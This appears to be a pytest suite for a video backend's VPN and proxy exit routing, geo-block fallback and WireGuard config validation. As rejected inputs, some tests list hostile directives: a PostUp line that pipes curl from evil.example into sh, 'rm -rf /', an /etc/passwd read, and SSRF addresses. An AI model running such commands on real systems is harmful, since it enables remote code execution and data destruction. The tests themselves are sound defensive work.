"""
Regression and security tests for YouTube VPN / authenticated proxy exit
routing, GeoIP closest-exit selection, geo-block fallback, bound-exit media
fetching, WireGuard config validation, and per-user BYO egress settings.
"""

from __future__ import annotations

import base64
import json
import os
import pathlib
import socket
import subprocess
from types import SimpleNamespace

import httpx
import pytest
from fastapi.testclient import TestClient
from yt_dlp.utils import DownloadError, GeoRestrictedError

import main
from core import config
from services import database, stream_owner
from services.egress import (
    EgressValidationError,
    ExitNode,
    NoExitAvailableError,
    classify_ytdlp_failure,
    egress,
    is_youtube_url,
    load_server_exits_from_config,
    redact_proxy_url,
    validate_egress_proxy_url,
    ytdlp_proxy_url,
)
from services.geoip import (
    distance_km,
    extract_client_country_header,
    extract_client_ip,
    geoip,
)
from services.wireguard import (
    WireGuardConfigError,
    parse_wireguard_config,
    render_wireproxy_config,
)

REPO_ROOT = pathlib.Path(__file__).resolve().parent.parent.parent

VALID_PRIV_KEY = base64.b64encode(bytes(range(32))).decode("ascii")
VALID_PUB_KEY = base64.b64encode(bytes(range(32, 64))).decode("ascii")
VALID_PSK = base64.b64encode(bytes(range(64, 96))).decode("ascii")

SAMPLE_WG_CONF = f"""[Interface]
PrivateKey = {VALID_PRIV_KEY}
Address = 10.5.0.2/16
DNS = 103.86.96.100

[Peer]
PublicKey = {VALID_PUB_KEY}
AllowedIPs = 0.0.0.0/0
Endpoint = 93.184.216.34:51820
PersistentKeepalive = 25
"""

DE_EXIT = ExitNode(
    id="de", label="Germany (WireGuard)", country="DE", kind="wireguard",
    proxy_url="socks5://wg-exit-de:1080", priority=10,
)
JP_EXIT = ExitNode(
    id="jp", label="Japan (WireGuard)", country="JP", kind="wireguard",
    proxy_url="socks5://wg-exit-jp:1080", priority=10,
)
US_PROXY_EXIT = ExitNode(
    id="us-proxy", label="US Auth Proxy", country="US", kind="proxy",
    proxy_url="http://alice:supersecret@93.184.216.35:8080", priority=20,
)


def _fake_yt_info(video_url: str = "https://rr1---sn-abc.googlevideo.com/videoplayback?itag=137&expire=9999999999"):
    return {
        "title": "Geo Test Video",
        "duration": 120,
        "webpage_url": "https://www.youtube.com/watch?v=dQw4w9WgXcQ",
        "extractor_key": "Youtube",
        "formats": [
            {
                "format_id": "137",
                "height": 1080,
                "width": 1920,
                "ext": "mp4",
                "vcodec": "avc1.640028",
                "acodec": "none",
                "tbr": 2500,
                "url": video_url,
            },
            {
                "format_id": "140",
                "abr": 128,
                "ext": "m4a",
                "vcodec": "none",
                "acodec": "mp4a.40.2",
                "url": "https://rr1---sn-abc.googlevideo.com/videoplayback?itag=140&expire=9999999999",
            },
        ],
    }


# ---------------------------------------------------------------------------
# 1. GeoIP extraction & closest-exit selection
# ---------------------------------------------------------------------------

class TestGeoIPAndExitSelection:
    def test_cf_ipcountry_header_wins_and_ignores_special_codes(self):
        assert extract_client_country_header({"CF-IPCountry": "jp"}) == "JP"
        assert extract_client_country_header({"cf-ipcountry": "DE"}) == "DE"
        assert extract_client_country_header({"CF-IPCountry": "XX"}) is None
        assert extract_client_country_header({"CF-IPCountry": "T1"}) is None

    def test_extract_client_ip_prefers_cf_then_first_public_xff(self):
        assert extract_client_ip(
            {"CF-Connecting-IP": "93.184.216.34", "X-Forwarded-For": "1.1.1.1"},
            "127.0.0.1",
        ) == "93.184.216.34"
        assert extract_client_ip(
            {"X-Forwarded-For": "172.28.0.2, 1.1.1.1, 10.0.0.1"},
            "127.0.0.1",
        ) == "1.1.1.1"

    @pytest.mark.asyncio
    async def test_geoip_skips_private_ips_and_caches_public_lookups(self):
        calls = []

        def handler(request: httpx.Request) -> httpx.Response:
            calls.append(str(request.url))
            return httpx.Response(200, json={"ip": "1.1.1.1", "country": "JP"})

        geoip.configure(
            url_template="http://geoip.test/{ip}",
            transport=httpx.MockTransport(handler),
        )
        assert await geoip.lookup_ip("127.0.0.1") is None
        assert await geoip.lookup_ip("172.28.0.10") is None
        assert calls == []

        assert await geoip.lookup_ip("1.1.1.1") == "JP"
        assert await geoip.lookup_ip("1.1.1.1") == "JP"
        assert len(calls) == 1

    @pytest.mark.asyncio
    async def test_closest_exit_selection_never_bypasses_same_country_server(self):
        egress.configure([DE_EXIT, JP_EXIT], require_exit=True)

        # User in Germany (even if hosting server is in Germany) MUST use DE exit first, never direct.
        de_plan = await egress.plan_exits(client_country="DE")
        assert [e.id for e in de_plan] == ["de", "jp"]

        # User in Japan picks JP first, DE as fallback.
        jp_plan = await egress.plan_exits(client_country="JP")
        assert [e.id for e in jp_plan] == ["jp", "de"]

        # Nearby European user (France / UK / Netherlands) picks DE before JP.
        for euro in ("FR", "GB", "NL", "PL"):
            plan = await egress.plan_exits(client_country=euro)
            assert [e.id for e in plan] == ["de", "jp"], euro

        # Nearby Asia-Pacific user (Korea / Taiwan / Australia / Singapore) picks JP before DE.
        for apac in ("KR", "TW", "AU", "SG"):
            plan = await egress.plan_exits(client_country=apac)
            assert [e.id for e in plan] == ["jp", "de"], apac

        assert distance_km("DE", "DE") == 0.0
        assert distance_km("FR", "DE") < distance_km("FR", "JP")
        assert distance_km("KR", "JP") < distance_km("KR", "DE")

    def test_youtube_url_detection_and_redaction(self):
        assert is_youtube_url("https://www.youtube.com/watch?v=dQw4w9WgXcQ")
        assert is_youtube_url("https://youtu.be/dQw4w9WgXcQ")
        assert is_youtube_url("https://rr1---sn-abc.googlevideo.com/videoplayback?itag=137")
        assert not is_youtube_url("https://www.twitch.tv/somechannel")
        assert not is_youtube_url("https://notyoutube.com/watch?v=1")
        assert redact_proxy_url("http://alice:supersecret@198.51.100.20:8080") == "http://***@198.51.100.20:8080"
        assert "supersecret" not in redact_proxy_url("http://alice:supersecret@198.51.100.20:8080")
        assert ytdlp_proxy_url("socks5://wg-exit-de:1080") == "socks5h://wg-exit-de:1080"

    def test_load_server_exits_supports_mixed_wireguard_and_authenticated_proxies(self, monkeypatch):
        payload = [
            {"id": "de", "country": "DE", "label": "Germany WG", "kind": "wireguard", "proxy_url": "socks5://wg-exit-de:1080"},
            {"id": "jp", "country": "JP", "label": "Japan WG", "kind": "wireguard", "proxy_url": "socks5://wg-exit-jp:1080"},
            {"id": "us-auth", "country": "US", "label": "US Auth", "kind": "proxy", "proxy_url": "http://u:p@198.51.100.20:8080"},
        ]
        monkeypatch.setattr(config, "YOUTUBE_EXITS_JSON", json.dumps(payload))
        monkeypatch.setattr(config, "YOUTUBE_EXITS_FILE", "")
        loaded = load_server_exits_from_config()
        assert [e.id for e in loaded] == ["de", "jp", "us-auth"]
        assert loaded[2].kind == "proxy"

    def test_load_server_exits_defaults_to_de_and_jp_when_vpn_enabled(self, monkeypatch):
        monkeypatch.setattr(config, "YOUTUBE_EXITS_JSON", "")
        monkeypatch.setattr(config, "YOUTUBE_EXITS_FILE", "")
        monkeypatch.setattr(config, "YOUTUBE_VPN_ENABLED", True)
        monkeypatch.setattr(config, "WG_EXIT_PROXY_USER", "wt")
        monkeypatch.setattr(config, "WG_EXIT_PROXY_PASS", "pw123")
        loaded = load_server_exits_from_config()
        assert [(e.id, e.country, e.kind) for e in loaded] == [
            ("de", "DE", "wireguard"),
            ("jp", "JP", "wireguard"),
        ]
        assert loaded[0].proxy_url == "socks5://wt:pw123@wg-exit-de:1080"
        assert loaded[1].proxy_url == "socks5://wt:pw123@wg-exit-jp:1080"


# ---------------------------------------------------------------------------
# 2. Geo-block detection, automatic fallback & bound-exit playback
# ---------------------------------------------------------------------------

class TestGeoBlockFallbackAndBoundExit:
    @pytest.mark.asyncio
    @pytest.mark.parametrize("direct_result", ["ok", "geo", "media_refused", "bot_check"])
    async def test_routes_each_video_from_germany_first(self, monkeypatch, direct_result):
        egress.configure([DE_EXIT, JP_EXIT], require_exit=False)
        tried = []
        probed = []

        def extract(url, opts):
            proxy = opts.get("proxy")
            tried.append(proxy or "direct")
            if not proxy and direct_result == "geo":
                inner = GeoRestrictedError("Not available in your country", countries=["JP"])
                raise DownloadError("geo", exc_info=(type(inner), inner, None))
            if not proxy and direct_result == "bot_check":
                opts["logger"].warning("Sign in to confirm you're not a bot.")
                return {"formats": []}
            return _fake_yt_info()

        async def open_media(client, url, headers, **_):
            probed.append(headers.get("Range"))
            return httpx.Response(403 if direct_result == "media_refused" else 206), None

        monkeypatch.setattr(main, "_extract_with_options", extract)
        monkeypatch.setattr(main, "open_upstream_stream", open_media)
        async with httpx.AsyncClient() as direct:
            async def direct_client():
                return direct

            monkeypatch.setattr(main, "get_proxy_client", direct_client)
            original = f"https://www.youtube.com/watch?v={direct_result}"
            result = await main.resolve_url(original, client_country="DE" if direct_result == "geo" else "JP")
            if direct_result == "ok":
                assert tried == ["direct"]
                assert probed and set(probed) == {"bytes=0-0"}
                assert result["resolved_exit"] == "direct"
            else:
                assert tried == ["direct", "socks5h://wg-exit-jp:1080"]
                assert result["resolved_exit"] == "jp"
            stream_owner.forget_all()
            cached = await main.resolve_url(original, client_country="DE")
            assert cached["resolved_exit"] == result["resolved_exit"]
            client = await egress.http_client_for_url(result["video_url"], direct, client_country="DE")
            assert (client is direct) == (direct_result == "ok")
            if client is not direct:
                assert client._wt_exit_id == "jp"
            else:
                egress.configure([JP_EXIT], require_exit=True)
                strict = await main.resolve_url(original, client_country="JP")
                assert tried == ["direct", "socks5h://wg-exit-jp:1080"]
                assert strict["resolved_exit"] == "jp"

    @pytest.mark.asyncio
    @pytest.mark.parametrize("manifest_exit", ["direct", "jp"])
    async def test_route_is_bound_to_the_signed_url_and_inherited_by_manifest_children(self, manifest_exit):
        egress.configure([DE_EXIT, JP_EXIT], require_exit=False)
        signed = "https://cdn.googlevideo.com/videoplayback?itag=137&clen=1000&lmt=1"
        direct_url = signed + "&sig=germany"
        regional_url = signed + "&sig=japan"
        playlist = "https://manifest.googlevideo.com/master.m3u8"
        stream_owner.remember({"stream_url": direct_url, "resolved_exit": "direct"})
        stream_owner.remember({"stream_url": regional_url, "resolved_exit": "jp"})
        stream_owner.remember({"stream_url": playlist, "resolved_exit": manifest_exit})
        main.rewrite_hls_manifest("#EXTM3U\nchild.m3u8\n", playlist, "/api/proxy?url=")
        child = "https://manifest.googlevideo.com/child.m3u8"
        main.rewrite_hls_manifest("#EXTM3U\n#EXTINF:5,\nfragment.ts\n", child, "/api/proxy?url=")
        async with httpx.AsyncClient() as direct:
            assert await egress.http_client_for_url(direct_url, direct, client_country="JP") is direct
            client = await egress.http_client_for_url(regional_url, direct, client_country="DE")
            assert client._wt_exit_id == "jp"
            for url in (child, "https://manifest.googlevideo.com/fragment.ts"):
                fetched = await egress.http_client_for_url(url, direct, client_country="DE")
                assert fetched is (direct if manifest_exit == "direct" else client)

    @pytest.mark.asyncio
    async def test_hls_checks_a_fragment_and_uses_the_redirected_playlist_base(self, monkeypatch):
        egress.configure([DE_EXIT, JP_EXIT], require_exit=False)
        master = "https://manifest.googlevideo.com/top.m3u8"
        redirected = "https://media.googlevideo.com/folder/top.m3u8"
        child = "https://media.googlevideo.com/folder/720.m3u8"
        fragment = "https://media.googlevideo.com/folder/first.ts"
        calls = []

        async with httpx.AsyncClient() as direct:
            async def direct_client():
                return direct

            async def open_media(client, url, headers, **_):
                assert client is direct
                calls.append((url, headers.get("Range")))
                if url == master:
                    return httpx.Response(200, text="#EXTM3U\n#EXT-X-STREAM-INF:BANDWIDTH=600000\n720.m3u8\n"), SimpleNamespace(url=redirected)
                if url == child:
                    return httpx.Response(200, text="#EXTM3U\n#EXTINF:5,\nfirst.ts\n"), SimpleNamespace(url=child)
                assert url == fragment and headers["Range"] == "bytes=0-0"
                return httpx.Response(206), SimpleNamespace(url=fragment)

            monkeypatch.setattr(main, "get_proxy_client", direct_client)
            monkeypatch.setattr(main, "open_upstream_stream", open_media)
            monkeypatch.setattr(main, "_extract_with_options", lambda *_: {
                "title": "HLS sample", "is_live": True,
                "formats": [{"url": master, "protocol": "m3u8_native", "height": 720,
                             "vcodec": "avc1", "acodec": "mp4a"}],
            })
            resolved = await main.resolve_url("https://youtu.be/hls-routing", client_country="JP")
            assert resolved["resolved_exit"] == "direct"
            assert calls == [(master, None), (child, None), (fragment, "bytes=0-0")]

            async with httpx.AsyncClient(transport=httpx.ASGITransport(app=main.app),
                                        base_url="http://testserver") as frontend:
                for url in (master, child):
                    result = await frontend.get("/api/proxy", params={"url": url, "user": "viewer@example.com"})
                    assert result.status_code == 200
            assert stream_owner.exit_of(fragment) == "direct"

    @pytest.mark.asyncio
    async def test_a_missing_bound_exit_never_reuses_the_url_on_another_exit(self):
        egress.configure([DE_EXIT], require_exit=False)
        media = "https://cdn.googlevideo.com/videoplayback?sig=japan"
        stream_owner.remember({"stream_url": media, "resolved_exit": "jp"})
        async with httpx.AsyncClient() as direct:
            with pytest.raises(NoExitAvailableError):
                await egress.http_client_for_url(media, direct)

    def test_classifier_detects_geo_restricted_exception_and_countries(self):
        inner = GeoRestrictedError(
            "The uploader has not made this video available in your country",
            countries=["JP", "KR"],
        )
        wrapped = DownloadError("ERROR: [youtube] xyz: not available in your country", exc_info=(type(inner), inner, None))
        result = classify_ytdlp_failure(wrapped, str(wrapped))
        assert result.is_geo_blocked is True
        assert result.available_countries == ("JP", "KR")

    def test_classifier_detects_copyright_geoblock_warning_and_proxy_errors(self):
        warn_res = classify_ytdlp_failure(
            None, "",
            warnings=["This video contains content from Sony Music, who has blocked it in your country on copyright grounds."],
        )
        assert warn_res.is_geo_blocked is True
        assert warn_res.is_proxy_error is False

        proxy_res = classify_ytdlp_failure(RuntimeError("Unable to connect to proxy"), "Unable to connect to proxy")
        assert proxy_res.is_geo_blocked is False
        assert proxy_res.is_proxy_error is True

    @pytest.mark.asyncio
    async def test_resolve_uses_closest_exit_and_falls_back_on_geoblock(self, monkeypatch):
        egress.configure([DE_EXIT, JP_EXIT], require_exit=True)
        tried_proxies: list[str | None] = []

        def fake_extract(url: str, opts: dict):
            proxy = opts.get("proxy")
            tried_proxies.append(proxy)
            if proxy and "wg-exit-de" in proxy:
                inner = GeoRestrictedError("The uploader has not made this video available in your country", countries=["JP"])
                raise DownloadError("ERROR: geo-restricted", exc_info=(type(inner), inner, None))
            return _fake_yt_info()

        monkeypatch.setattr(main, "_extract_with_options", fake_extract)

        # User is in DE -> tries DE first (NEVER direct!), hits geo-block, automatically switches to JP.
        result = await main.resolve_url(
            "https://www.youtube.com/watch?v=geoblock001",
            user_email="alice@example.com",
            client_country="DE",
            refresh=True,
        )
        assert tried_proxies == ["socks5h://wg-exit-de:1080", "socks5h://wg-exit-jp:1080"]
        assert result["resolved_exit"] == "jp"
        assert result["resolved_exit_country"] == "JP"
        assert stream_owner.exit_of(result["video_url"]) == "jp"

    @pytest.mark.asyncio
    async def test_resolve_detects_warning_only_geoblock_and_jumps_to_available_country(self, monkeypatch):
        egress.configure([US_PROXY_EXIT, DE_EXIT, JP_EXIT], require_exit=True)
        tried: list[str] = []

        def fake_extract(url: str, opts: dict):
            proxy = opts.get("proxy", "")
            tried.append(proxy)
            if "93.184.216.35" in proxy:
                # Simulate yt-dlp with ignore_no_formats_error emitting a copyright geo-block warning.
                opts["logger"].warning("Video unavailable. This video contains content from SME, who has blocked it in your country on copyright grounds")
                return {"title": "Blocked", "formats": []}
            if "wg-exit-de" in proxy:
                inner = GeoRestrictedError("Not available in your country", countries=["JP"])
                raise DownloadError("geo", exc_info=(type(inner), inner, None))
            return _fake_yt_info()

        monkeypatch.setattr(main, "_extract_with_options", fake_extract)

        result = await main.resolve_url(
            "https://www.youtube.com/watch?v=geoblock002",
            client_country="US",
            refresh=True,
        )
        assert len(tried) == 3
        assert result["resolved_exit"] == "jp"

    @pytest.mark.asyncio
    async def test_resolve_never_bypasses_to_direct_when_all_exits_geoblocked(self, monkeypatch):
        egress.configure([DE_EXIT, JP_EXIT], require_exit=True)
        tried: list[str | None] = []

        def always_blocked(url: str, opts: dict):
            tried.append(opts.get("proxy"))
            raise DownloadError("Video unavailable. The uploader has not made this video available in your country")

        monkeypatch.setattr(main, "_extract_with_options", always_blocked)

        with pytest.raises(main.HTTPException) as exc:
            await main.resolve_url(
                "https://www.youtube.com/watch?v=geoblock003",
                client_country="DE",
                refresh=True,
            )
        assert exc.value.status_code == 451
        assert tried == ["socks5h://wg-exit-de:1080", "socks5h://wg-exit-jp:1080"]
        assert None not in tried

    @pytest.mark.asyncio
    async def test_resolve_fails_over_on_proxy_transport_error(self, monkeypatch):
        egress.configure([DE_EXIT, JP_EXIT], require_exit=True)
        tried: list[str | None] = []

        def fake_extract(url: str, opts: dict):
            proxy = opts.get("proxy")
            tried.append(proxy)
            if proxy and "wg-exit-de" in proxy:
                raise DownloadError("Unable to download webpage: Connection refused (SOCKS)")
            return _fake_yt_info()

        monkeypatch.setattr(main, "_extract_with_options", fake_extract)

        result = await main.resolve_url(
            "https://www.youtube.com/watch?v=proxyfail01",
            client_country="DE",
            refresh=True,
        )
        assert tried == ["socks5h://wg-exit-de:1080", "socks5h://wg-exit-jp:1080"]
        assert result["resolved_exit"] == "jp"

    @pytest.mark.asyncio
    async def test_bound_exit_routes_media_fetches_and_blocks_client_spoofing(self):
        egress.configure([DE_EXIT, JP_EXIT], require_exit=True)
        video = {
            "original_url": "https://www.youtube.com/watch?v=bound001",
            "stream_url": "https://rr1---sn-jp.googlevideo.com/videoplayback?itag=137&clen=100",
            "video_url": "https://rr1---sn-jp.googlevideo.com/videoplayback?itag=137&clen=100",
            "resolved_by": "alice@example.com",
            "resolved_exit": "jp",
            "resolved_exit_country": "JP",
        }
        stream_owner.remember(video)
        assert stream_owner.exit_of(video["video_url"]) == "jp"

        direct = httpx.AsyncClient()
        try:
            chosen = await egress.http_client_for_url(video["video_url"], direct)
            assert chosen is not direct
            assert getattr(chosen, "_wt_exit_id", None) == "jp"
        finally:
            await direct.aclose()

        # Client spoofing a different exit or foreign URL must be stripped.
        forged = {
            "original_url": video["original_url"],
            "stream_url": "https://evil.example.com/payload.mp4",
            "resolved_exit": "user:victim@example.com",
        }
        stream_owner.sanitize_client_video(forged, video)
        assert "resolved_exit" not in forged

        # Legitimate copy matching cached stream URLs restores server's resolved_exit.
        legit = {
            "original_url": video["original_url"],
            "stream_url": video["stream_url"],
            "video_url": video["video_url"],
            "resolved_exit": "user:attacker@example.com",
        }
        stream_owner.sanitize_client_video(legit, video)
        assert legit["resolved_exit"] == "jp"

    @pytest.mark.asyncio
    async def test_require_exit_refuses_direct_youtube_when_no_exits_configured(self):
        egress.configure([], require_exit=True)
        direct = httpx.AsyncClient()
        try:
            with pytest.raises(NoExitAvailableError):
                await egress.http_client_for_url(
                    "https://rr1---sn-abc.googlevideo.com/videoplayback?itag=140",
                    direct,
                )
        finally:
            await direct.aclose()


# ---------------------------------------------------------------------------
# 3. WireGuard validation & SSRF / injection hardening
# ---------------------------------------------------------------------------

class TestWireGuardValidation:
    def test_parses_nordvpn_style_config_and_normalizes_slash16_to_slash32(self):
        parsed = parse_wireguard_config(SAMPLE_WG_CONF, validate_public_endpoint=True)
        assert parsed.addresses == ("10.5.0.2/32",)
        assert parsed.dns == ("103.86.96.100",)
        assert parsed.endpoint_ip == "93.184.216.34"
        assert parsed.endpoint_port == 51820

        rendered = render_wireproxy_config(
            parsed,
            bind_address="127.0.0.1:41000",
            username="u1",
            password="p1",
            pin_endpoint_ip=True,
        )
        assert "Address = 10.5.0.2/32" in rendered
        assert "Endpoint = 93.184.216.34:51820" in rendered
        assert "[Socks5]" in rendered
        assert "Username = u1" in rendered

    @pytest.mark.parametrize("bad_line", [
        "PostUp = curl http://evil.example/pwn | sh",
        "PreUp = id",
        "PostDown = rm -rf /",
        "Table = off",
        "SaveConfig = true",
        "WGConfig = /etc/passwd",
        "DNS = 127.0.0.1",
        "DNS = 169.254.169.254",
    ])
    def test_rejects_dangerous_wg_quick_and_wireproxy_directives(self, bad_line):
        raw = SAMPLE_WG_CONF.replace("DNS = 103.86.96.100", bad_line)
        with pytest.raises(WireGuardConfigError):
            parse_wireguard_config(raw, validate_public_endpoint=True)

    @pytest.mark.parametrize("extra_section", [
        "\n[TCPClientTunnel]\nBindAddress = 127.0.0.1:9999\nTarget = 127.0.0.1:8000\n",
        "\n[Socks5]\nBindAddress = 0.0.0.0:1080\n",
        "\n[STDIOTunnel]\nTarget = 127.0.0.1:22\n",
    ])
    def test_rejects_disallowed_wireproxy_sections(self, extra_section):
        with pytest.raises(WireGuardConfigError):
            parse_wireguard_config(SAMPLE_WG_CONF + extra_section, validate_public_endpoint=True)

    def test_rejects_env_var_injection_in_keys(self):
        raw = SAMPLE_WG_CONF.replace(VALID_PRIV_KEY, "$CLOUDFLARED_TOKEN")
        with pytest.raises(WireGuardConfigError):
            parse_wireguard_config(raw, validate_public_endpoint=True)

    @pytest.mark.parametrize("endpoint", [
        "127.0.0.1:51820",
        "10.0.0.1:51820",
        "172.28.0.5:51820",
        "192.168.1.1:51820",
        "169.254.169.254:51820",
        "[::1]:51820",
    ])
    def test_rejects_private_and_loopback_endpoints_ssrf(self, endpoint):
        raw = SAMPLE_WG_CONF.replace("93.184.216.34:51820", endpoint)
        with pytest.raises(WireGuardConfigError):
            parse_wireguard_config(raw, validate_public_endpoint=True)

    def test_rejects_hostname_resolving_to_private_ip(self, monkeypatch):
        monkeypatch.setattr(socket, "getaddrinfo", lambda *a, **k: [
            (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("172.28.0.10", 51820)),
        ])
        raw = SAMPLE_WG_CONF.replace("93.184.216.34:51820", "wg-exit-de:51820")
        with pytest.raises(WireGuardConfigError):
            parse_wireguard_config(raw, validate_public_endpoint=True)


# ---------------------------------------------------------------------------
# 4. Per-user BYO Proxy & WireGuard REST endpoints, encryption & isolation
# ---------------------------------------------------------------------------

class TestUserEgressAPI:
    def test_requires_authentication(self):
        client = TestClient(main.app)
        assert client.get("/api/user/egress").status_code == 401
        assert client.put("/api/user/egress", json={"mode": "auto"}).status_code == 401
        assert client.delete("/api/user/egress").status_code == 401
        assert client.post("/api/user/egress/test").status_code == 401

    def test_user_proxy_ssrf_rejected(self):
        client = TestClient(main.app)
        for bad in (
            "http://127.0.0.1:8000",
            "socks5://172.28.0.5:1080",
            "http://169.254.169.254:80",
            "file:///etc/passwd",
            "http://198.51.100.10:8080/path",
        ):
            res = client.put(
                "/api/user/egress?user=alice@example.com",
                json={"mode": "proxy", "proxy_url": bad},
            )
            assert res.status_code == 400, f"expected 400 for {bad}, got {res.status_code}"

    @pytest.mark.asyncio
    async def test_proxy_and_wireguard_secrets_encrypted_never_returned_and_isolated(self):
        egress.configure([DE_EXIT, JP_EXIT], require_exit=False)
        client = TestClient(main.app)

        # Save personal authenticated proxy for Alice.
        secret_pw = "UltraSecretProxyPass999"
        res = client.put(
            "/api/user/egress?user=alice@example.com",
            json={
                "mode": "proxy",
                "proxy_url": f"socks5://alice:{secret_pw}@93.184.216.36:1080",
                "fallback_to_server": True,
            },
        )
        assert res.status_code == 200
        body = res.json()["egress"]
        assert body["mode"] == "proxy"
        assert body["configured"] is True
        assert body["proxy_display"] == "socks5://***@93.184.216.36:1080"
        assert secret_pw not in res.text

        # Raw database column must be encrypted — plaintext password never on disk.
        raw_row = await database.get_user_egress("alice@example.com")
        assert raw_row is not None
        assert secret_pw not in raw_row["config_encrypted"]

        # Alice's plan puts her personal exit first, then server exits.
        alice_plan = await egress.plan_exits(user_email="alice@example.com", client_country="DE")
        assert [e.id for e in alice_plan] == ["user:alice@example.com", "de", "jp"]
        assert await egress.video_routes(user_email="alice@example.com", client_country="DE") == alice_plan

        # Bob MUST NOT see or use Alice's personal proxy!
        bob_plan = await egress.plan_exits(user_email="bob@example.com", client_country="DE")
        assert [e.id for e in bob_plan] == ["de", "jp"]
        assert await egress.video_routes(user_email="bob@example.com", client_country="DE") == [None, *bob_plan]

        # Upload WireGuard config for Alice — private key never returned or stored in plaintext.
        res_wg = client.put(
            "/api/user/egress?user=alice@example.com",
            json={
                "mode": "wireguard",
                "wireguard_config": SAMPLE_WG_CONF,
                "fallback_to_server": False,
            },
        )
        assert res_wg.status_code == 200
        wg_body = res_wg.json()["egress"]
        assert wg_body["mode"] == "wireguard"
        assert wg_body["wireguard_endpoint"] == "93.184.216.34:51820"
        assert wg_body["wireguard_address"] == "10.5.0.2/32"
        assert VALID_PRIV_KEY not in res_wg.text

        raw_wg_row = await database.get_user_egress("alice@example.com")
        assert VALID_PRIV_KEY not in raw_wg_row["config_encrypted"]

        # With fallback_to_server=False, only Alice's personal WireGuard is planned.
        alice_wg_only = await egress.plan_exits(user_email="alice@example.com", client_country="JP")
        assert [e.id for e in alice_wg_only] == ["user:alice@example.com"]
        assert await egress.video_routes(user_email="alice@example.com", client_country="JP") == alice_wg_only

        # DELETE wipes config and resets to auto.
        res_del = client.delete("/api/user/egress?user=alice@example.com")
        assert res_del.status_code == 200
        del_body = res_del.json()["egress"]
        assert del_body["mode"] == "auto"
        assert del_body["has_proxy"] is False
        assert del_body["has_wireguard"] is False
        assert await database.get_user_egress("alice@example.com") is None

    def test_admin_overview_redacts_server_exit_credentials(self, monkeypatch):
        monkeypatch.setattr(config, "ADMIN_EMAILS", frozenset({"admin@example.com"}))
        egress.configure([DE_EXIT, US_PROXY_EXIT], require_exit=True)
        client = TestClient(main.app)
        res = client.get("/api/admin/overview?user=admin@example.com")
        assert res.status_code == 200
        assert "supersecret" not in res.text
        yt_exits = res.json()["youtube_exits"]
        assert yt_exits["enabled"] is True
        assert [e["id"] for e in yt_exits["exits"]] == ["de", "us-proxy"]
        assert yt_exits["exits"][1]["endpoint"] == "http://***@93.184.216.35:8080"


# ---------------------------------------------------------------------------
# 5. Deployment & packaging contract assertions
# ---------------------------------------------------------------------------

class TestWireGuardDeploymentContract:
    def test_gitignore_ignores_real_wireguard_configs_and_egress_key(self):
        gitignore = (REPO_ROOT / ".gitignore").read_text(encoding="utf-8")
        assert "wireguard/*.conf" in gitignore
        assert "!wireguard/example.conf" in gitignore
        assert "backend/data/.egress.key" in gitignore

    def test_wireguard_sidecar_dockerfile_is_non_root_and_checksum_verified(self):
        dockerfile = (REPO_ROOT / "wireguard" / "Dockerfile").read_text(encoding="utf-8")
        assert "USER appuser" in dockerfile
        assert "sha256sum -c" in dockerfile

    def test_wireguard_entrypoint_normalizes_slash16_to_slash32(self, tmp_path):
        script = (REPO_ROOT / "wireguard" / "entrypoint.sh").read_text(encoding="utf-8")
        assert "normalize_addresses" in script
        assert '"/32"' in script
        assert '"/128"' in script

    @pytest.mark.parametrize("compose", ["docker-compose.yml", "deploy/docker-compose.yml"])
    def test_compose_files_wire_de_and_jp_vpn_exits_and_backend_env(self, compose):
        text = (REPO_ROOT / compose).read_text(encoding="utf-8")
        assert "wg-exit-de:" in text
        assert "wg-exit-jp:" in text
        assert "YOUTUBE_VPN_ENABLED" in text
        assert "YOUTUBE_EXITS" in text
        assert "USER_EGRESS_SECRET" in text
        assert "cap_add:" not in text

    def test_sync_preserves_remote_wireguard_secrets(self):
        sync = (REPO_ROOT / "deploy" / "sync.sh").read_text(encoding="utf-8")
        assert "--include='wireguard/example.conf'" in sync
        assert "--exclude='wireguard/*.conf'" in sync
        assert "wireguard" in sync
